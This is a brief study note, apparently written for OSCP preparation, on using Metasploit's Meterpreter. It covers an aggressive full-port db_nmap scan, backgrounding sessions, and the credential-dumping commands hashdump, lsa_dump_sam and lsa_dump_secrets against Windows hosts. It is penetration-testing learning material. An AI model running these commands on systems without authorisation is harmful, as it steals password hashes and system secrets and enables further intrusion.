---
permalink: oscp/techniques/metasploit/meterpreter
title: Meterpreter
type: note
---

## Using Meterpreter

#### Scanning Targets
```bash
db_nmap -sV -p- -T5 <IP>
```

- can check the results with the `hosts` and `services` command

#### Backgrounding Session
```bash
meterpreter > bg
```

#### Dumping Hashes
```
meterpreter > hashdump
```

#### More verbose hash dump
```bash
meterpreter > lsa_dump_sam
```

## LSA Secret Dump 
```bash
meterpreter > lsa_dump_secrets
```
- Secrets that windows needs to use